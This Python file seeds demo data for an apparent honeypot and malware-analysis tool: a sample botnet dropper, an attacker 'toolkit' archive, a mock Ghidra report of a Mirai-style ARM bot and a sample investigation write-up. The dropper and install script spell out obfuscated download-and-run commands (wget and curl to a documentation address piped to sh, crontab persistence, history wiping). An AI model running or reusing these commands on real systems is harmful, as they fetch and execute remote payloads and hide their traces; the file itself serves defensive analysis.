# SPDX-License-Identifier: GPL-2.0-or-later
# Copyright (C) 2026 The LanPulse authors
"""Sample data for demo mode (`app.py --demo`) so the malware views show what a real capture looks like.

Nothing here is malware. The dropper script and archive are harmless text written to look like what attackers send,
and they go through the same analysis as a real capture. The Ghidra report is written in the format the report script
produces, for the demo ARM file, and its string table is decrypted by the real decryptor when the report is stored.
Every domain and address is a reserved documentation name (example.net, 203.0.113.0/24, 198.51.100.0/24).
"""
import base64
import io
import json
import logging
import tarfile
import time

log = logging.getLogger("lanpulse.demo")

# A dropper written the way botnets hide theirs: the download command is built from pieces, the URL is base64 and the
# per-processor loop is the usual "try every build until one runs".
_INNER = (b"cd /tmp || cd /var/run || cd /mnt\n"
          b"for a in arm arm5 arm7 mips mpsl x86; do\n"
          b"  wget http://203.0.113.50/bins/sora.$a -O .s; chmod 777 .s; ./.s sora.$a; rm -f .s\n"
          b"done\n")
DROPPER = (b"#!/bin/sh\n"
           b"w=wg; g=et; u=$(echo aHR0cDovLzIwMy4wLjExMy41MC9iaW5zLw== | base64 -d)\n"
           b"echo " + base64.b64encode(_INNER) + b" | base64 -d | sh\n"
           b"$w$g ${u}loader.sh -O- | sh\n"
           b"history -c\n")


def demo_archive() -> bytes:
    """A small tar.gz like the "toolkits" attackers upload over FTP: a script and a config file."""
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        for name, data in (("kit/install.sh", b"#!/bin/sh\ncrontab -l | { cat; echo '*/5 * * * * /tmp/.k/run'; } "
                                              b"| crontab -\ncurl -s http://203.0.113.50/k/run -o /tmp/.k/run\n"),
                           ("kit/config.json", b'{"pool": "stratum+tcp://pool.example.net:3333", "threads": 2}\n')):
            info = tarfile.TarInfo(name)
            info.size, info.mtime, info.mode = len(data), 1764720000, 0o755
            tar.addfile(info, io.BytesIO(data))
    return buf.getvalue()


# Plain text of the demo bot's string table, encrypted below the way classic Mirai does (one XOR byte, 0x22).
_TABLE = [b"cnc.example.net\0", b"\x00\x17", b"report.example.net\0", b"\x00\x30", b"/proc/\0", b"/exe\0",
          b"/dev/watchdog\0", b"/dev/misc/watchdog\0", b"enable\0", b"system\0", b"shell\0", b"sh\0",
          b"ncorrect\0", b"assword\0", b"ogin\0", b"/bin/busybox SORA\0", b"SORA: applet not found\0"]

_C_CONNECT = """void FUN_00008218(void)
{
  int fd;
  struct sockaddr_in addr;

  table_unlock_val(1);                       /* cnc.example.net */
  addr.sin_family = 2;
  addr.sin_port = *(ushort *)table_retrieve_val(2,0);   /* 23 */
  while( true ) {
    fd = sys_socket(2,1,0);
    sys_fcntl(fd,4,sys_fcntl(fd,3,0) | 0x800);
    resolve_cnc_addr(&addr);
    sys_connect(fd,&addr,0x10);
    if (FUN_00008a40(fd) != 0) break;
    sys_close(fd);
    sys_nanosleep(&DAT_0001c2f0,0);
  }
  FUN_00009104(fd);                          /* wait for attack commands */
  return;
}"""
_C_KILLER = """void FUN_0000b3c0(void)
{
  int dir;
  char path [64];

  table_unlock_val(5);                       /* /proc/ */
  table_unlock_val(6);                       /* /exe */
  dir = sys_open("/proc/",0x10000,0);
  while (FUN_0000c0e8(dir,path) != 0) {
    if (FUN_0000b7a4(path) != 0) {           /* not our own process */
      sys_kill(FUN_0000c214(path),9);
    }
  }
  sys_close(dir);
  return;
}"""
_C_WATCHDOG = """void FUN_0000a95c(void)
{
  int fd;
  undefined4 one;

  one = 1;
  fd = sys_open(table_retrieve_val(7,0),2,0);      /* /dev/watchdog */
  if (fd == -1) {
    fd = sys_open(table_retrieve_val(8,0),2,0);    /* /dev/misc/watchdog */
  }
  if (fd != -1) {
    sys_ioctl(fd,0x80045704,&one);           /* WDIOC_SETOPTIONS: stop the reboot timer */
    sys_close(fd);
  }
  return;
}"""


def ghidra_report(sha: str) -> dict:
    """A finished Ghidra result for the demo ARM file, in the shape LanPulseReport.java writes."""
    entries = [{"id": i + 1, "address": "0001%04x" % (0xa000 + 0x20 * i), "hex": bytes(c ^ 0x22 for c in p).hex()}
               for i, p in enumerate(_TABLE)]
    fn = lambda name, addr, size, score, why, callers=1, sys=0, nums=(): {   # noqa: E731
        "name": name, "address": addr, "size": size, "score": score, "why": why, "callers": callers,
        "syscalls": sys, "syscall_numbers": list(nums), "wrapper_for": ""}
    functions = [
        fn("FUN_00008218", "00008218", 412, 46, ["calls sys_socket, sys_connect, sys_fcntl", "uses 2 strings from the table",
                                                  "direct kernel calls: socket, connect, fcntl, close, nanosleep"], 1, 5, (281, 283, 55, 6, 162)),
        fn("FUN_0000b3c0", "0000b3c0", 688, 38, ["calls sys_open, sys_kill", "2 telling string(s)",
                                                  "direct kernel calls: open, getdents64, kill"], 1, 3, (5, 217, 37)),
        fn("FUN_00009c70", "00009c70", 1240, 34, ["builds a table of 17 encrypted strings", "26 XOR instructions (possible decoding)"], 2),
        fn("FUN_0000d018", "0000d018", 932, 30, ["calls sys_socket, sys_sendto", "direct kernel calls: socket, sendto, setsockopt"],
           3, 3, (281, 290, 294)),
        fn("FUN_0000a95c", "0000a95c", 164, 22, ["2 telling string(s)", "direct kernel calls: open, ioctl, close"], 1, 3, (5, 54, 6)),
        fn("FUN_0000e4a8", "0000e4a8", 520, 18, ["calls sys_fork, sys_setsid", "direct kernel calls: fork, setsid, chdir"], 1, 3, (2, 66, 12)),
        fn("FUN_0000f1d0", "0000f1d0", 300, 12, ["6 XOR instructions (possible decoding)"], 4),
    ]
    for name, addr, call in (("sys_socket", "00011a10", "socket"), ("sys_connect", "00011a30", "connect"),
                             ("sys_kill", "00011b90", "kill"), ("sys_fork", "00011c04", "fork")):
        functions.append({**fn(name, addr, 24, 0, ["wrapper for the " + call + " kernel call"], 6), "wrapper_for": call})
    strings = [{"address": "0001c004", "value": "/bin/busybox", "used_by": ["FUN_0000b3c0"]},
               {"address": "0001c014", "value": "/dev/watchdog", "used_by": ["FUN_0000a95c"]},
               {"address": "0001c030", "value": "stratum+tcp://pool.example.net:3333", "used_by": ["FUN_0000f1d0"]},
               {"address": "0001c058", "value": "/proc/net/route", "used_by": ["FUN_0000d018"]},
               {"address": "0001c070", "value": "POST /cdn-cgi/", "used_by": ["FUN_0000d018"]}]
    report = {
        "schema": 3, "ghidra_version": "12.1.4",
        "program": {"big_endian": False, "format": "Executable and Linking Format (ELF)", "language": "ARM:LE:32:v5t",
                    "compiler": "default", "image_base": "00008000", "entry_points": ["000081a0"],
                    "blocks": [{"name": ".text", "start": "00008000", "size": 74512, "perm": "r-x"},
                               {"name": ".rodata", "start": "0001c000", "size": 6820, "perm": "r--"},
                               {"name": ".data", "start": "00026000", "size": 512, "perm": "rw-"}]},
        "go": None, "unpacked": "upx", "language": "", "go_notes": [],
        "function_count": 187, "syscall_table": "arm", "wrappers_named": 22,
        "kernel_calls": {"socket": 4, "connect": 2, "sendto": 3, "setsockopt": 2, "fcntl": 4, "open": 5, "close": 7,
                         "read": 3, "write": 2, "kill": 2, "fork": 2, "setsid": 1, "chdir": 1, "getdents64": 1,
                         "ioctl": 1, "nanosleep": 3, "prctl": 1, "unlink": 1},
        "string_table": {"init": "00009c70", "init_name": "FUN_00009c70", "adder": "00009bd0", "entries": entries,
                         "key_candidates": []},
        "string_table_search": {"supported": True, "candidates": 1, "tried": []},
        "imports": [], "functions": functions, "strings": strings,
        "decompiled": [{"name": "FUN_00008218", "address": "00008218", "score": 46, "why": functions[0]["why"],
                        "truncated": False, "c": _C_CONNECT},
                       {"name": "FUN_0000b3c0", "address": "0000b3c0", "score": 38, "why": functions[1]["why"],
                        "truncated": False, "c": _C_KILLER},
                       {"name": "FUN_0000a95c", "address": "0000a95c", "score": 22, "why": functions[4]["why"],
                        "truncated": False, "c": _C_WATCHDOG}],
    }
    return report


def ghidra_index(report: dict) -> dict:
    """The investigator's index for the demo report: who calls what, and the decompiled C by address."""
    calls = {"FUN_000081a0": ["FUN_0000a95c", "FUN_0000e4a8", "FUN_00009c70", "FUN_0000b3c0", "FUN_00008218"],
             "FUN_00008218": ["sys_socket", "sys_connect", "FUN_00008a40", "FUN_00009104"],
             "FUN_0000b3c0": ["sys_kill", "FUN_0000c0e8", "FUN_0000b7a4", "FUN_0000c214"],
             "FUN_00009104": ["FUN_0000d018", "FUN_0000f1d0"], "FUN_0000e4a8": ["sys_fork"]}
    called_by: dict[str, list[str]] = {}
    for caller, callees in calls.items():
        for c in callees:
            called_by.setdefault(c, []).append(caller)
    strings_by = {}
    for st in report.get("strings", []):
        for u in st.get("used_by", []):
            strings_by.setdefault(u, []).append(st["value"])
    names = {f["name"] for f in report.get("functions", [])} | set(calls) | set(called_by)
    by_name = {f["name"]: f for f in report.get("functions", [])}
    fns = []
    for n in sorted(names):
        f = by_name.get(n, {"name": n, "address": n.split("_")[-1] if n.startswith("FUN_") else "", "size": 0,
                            "score": 0, "why": []})
        kc = [w.split(": ", 1)[1] for w in f.get("why", []) if w.startswith("direct kernel calls: ")]
        fns.append({"name": n, "address": f.get("address", ""), "size": f.get("size", 0), "score": f.get("score", 0),
                    "why": f.get("why", []), "calls": calls.get(n, []), "called_by": called_by.get(n, []),
                    "strings": strings_by.get(n, []), "kernel_calls": kc[0].split(", ") if kc else []})
    return {"schema": 1, "functions": fns, "decompiled": {d["address"]: d["c"] for d in report.get("decompiled", [])},
            "strings": report.get("strings", [])}


# The steps of a sample "Investigate step by step" run. The tool results are produced by the real tools when the demo is
# seeded; only the model's side (its reasons and the final report) is written here.
_STEPS = [
    ("LanPulse decrypted a string table. Read it first: it usually holds the C2 name and port.", "string_table", {}),
    ("See which of the author's functions Ghidra flagged.", "list_functions", {"limit": 10}),
    ("The top function makes socket and connect calls. Check whether it uses the table entries.", "function",
     {"name_or_address": "FUN_00008218"}),
    ("Second function kills processes. Find out which ones.", "function", {"name_or_address": "FUN_0000b3c0"}),
    ("The watchdog strings suggest it stops the device from rebooting. Confirm.", "function",
     {"name_or_address": "FUN_0000a95c"}),
    ("The plain strings include a mining pool. Check where it is used.", "search_strings", {"query": "stratum"}),
]
_ANSWER = """## Summary
A Mirai-family bot for 32-bit ARM (self-labelled **SORA** in its string table). It connects to its operator, disables the
hardware watchdog so the device can't reboot itself clean, kills other processes and waits for attack commands.

## Evidence
- **C2:** the decrypted table holds `cnc.example.net` (entry 1) and port **23** (entry 2, read as a port). `FUN_00008218 (C2 connect loop)` loads both, opens a socket and reconnects in a loop.
- **Persistence on the device:** `FUN_0000a95c (watchdog disable)` opens `/dev/watchdog` or `/dev/misc/watchdog` and sends `WDIOC_SETOPTIONS`.
- **Competition removal:** `FUN_0000b3c0 (process killer)` walks `/proc/` and sends signal 9 to other programs.
- **Attacks:** `FUN_0000d018` builds raw packets with `sendto` (likely flooding).
- **Mining:** a `stratum+tcp://pool.example.net:3333` string is used by `FUN_0000f1d0`.

## Indicators
- `cnc[.]example[.]net`, `report[.]example[.]net` (report server, entry 3), `pool[.]example[.]net:3333`

## Confidence
High for the C2 name, port and watchdog behaviour, which were read directly. Medium for flooding, which is inferred from kernel calls only. "SORA" is the author's own label, not attribution.

## Defensive actions
Block the domains above at DNS, look for outbound Telnet from IoT devices, and change default Telnet logins."""


def seed(nm, elf_sha: str):
    """Adds the extra demo captures and the Ghidra result. Safe to call more than once."""
    han, ghidra = getattr(nm, "honeyan", None), getattr(nm, "ghidra", None)
    if han is None:
        return
    try:
        han.add_sample(DROPPER, {"ip": "198.51.100.23", "url": "http://203.0.113.50/bins/i.sh", "name": "i.sh"}, quiet=True)
        han.add_sample(demo_archive(), {"ip": "192.0.2.77", "url": "ftp upload", "name": "kit.tar.gz"}, quiet=True)
    except Exception:
        log.warning("could not add the demo captures", exc_info=True)
    if ghidra is None or not elf_sha or (ghidra.reports / (elf_sha + ".json")).exists():
        return
    try:
        import ghidralook
        report = ghidralook.clean_report(ghidra_report(elf_sha))     # same checks as a real run
        report["mirai_table"] = ghidralook.decrypt_table(report.get("string_table"))
        ghidra._save(elf_sha, {"status": "done", "report": report, "iocs": ghidralook.report_iocs(report),
                               "seconds": 41.6, "analyzed_at": time.time() - 2 * 3600, "demo": True})
    except Exception:
        log.warning("could not store the demo Ghidra report", exc_info=True)
        return
    try:
        import ghidratools
        index = ghidra_index(report)
        ghidra._publish(ghidra.reports / (elf_sha + ".index.json"), index)
        ws = ghidratools.Workspace(report, index, b"")
        steps = [{"n": i + 1, "thought": thought, "tool": tool, "args": args, "ok": True,
                  "result": ws.call(tool, args)[:1500], "ms": 3 + i} for i, (thought, tool, args) in enumerate(_STEPS)]
        started = time.time() - 3600
        inv = {"state": "done", "sha256": elf_sha, "question": "", "steps": steps, "answer": _ANSWER, "error": "",
               "provider": "demo", "model": "sample investigation (demo mode)", "local": True, "started": started,
               "finished": started + 96, "max_steps": 14, "demo": True}
        ghidra._publish(ghidra.reports / (elf_sha + ".investigation.json"), inv)
    except Exception:
        log.warning("could not store the demo investigation", exc_info=True)


if __name__ == "__main__":     # print the demo report, for checking by eye
    print(json.dumps(ghidra_report("0" * 64), indent=1)[:2000])
